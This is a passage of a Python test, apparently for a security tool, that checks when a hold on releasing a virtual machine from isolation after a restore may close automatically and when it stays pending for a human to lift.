        ("w-old_recovery_complete", "Restore completed, lift held by the rule (case 1): neutralization not "
                                    "proven: …", 1, True),
        ("w-old_recovery_complete", "Restore completed, lift held: a detection on the VM after the restore since "
                                    "the verdict (rule-x, …): only a human lifts it", 1, False),
        ("w-unknown_recovery_complete", acted, 1, False),
        ("w-old_recovery_complete", acted, 2, False),
    )
    for sid, reason, times, closes in cases:
        for _ in range(times):
            escalations.record(signal_id=sid, resource_id=vm, action="release_isolation",
                               escalation_type="release_hold", reason=reason)
        card = next(e["id"] for e in escalations.pending() if e.get("resource_id") == vm)
        assert (close_held(lift, vm, verdict) == [card]) is closes, (sid, reason, times)
        if not closes:
            assert escalations.card_of(card).get("status") == "pending", (sid, reason)
            escalations.resolve(card, "next case")
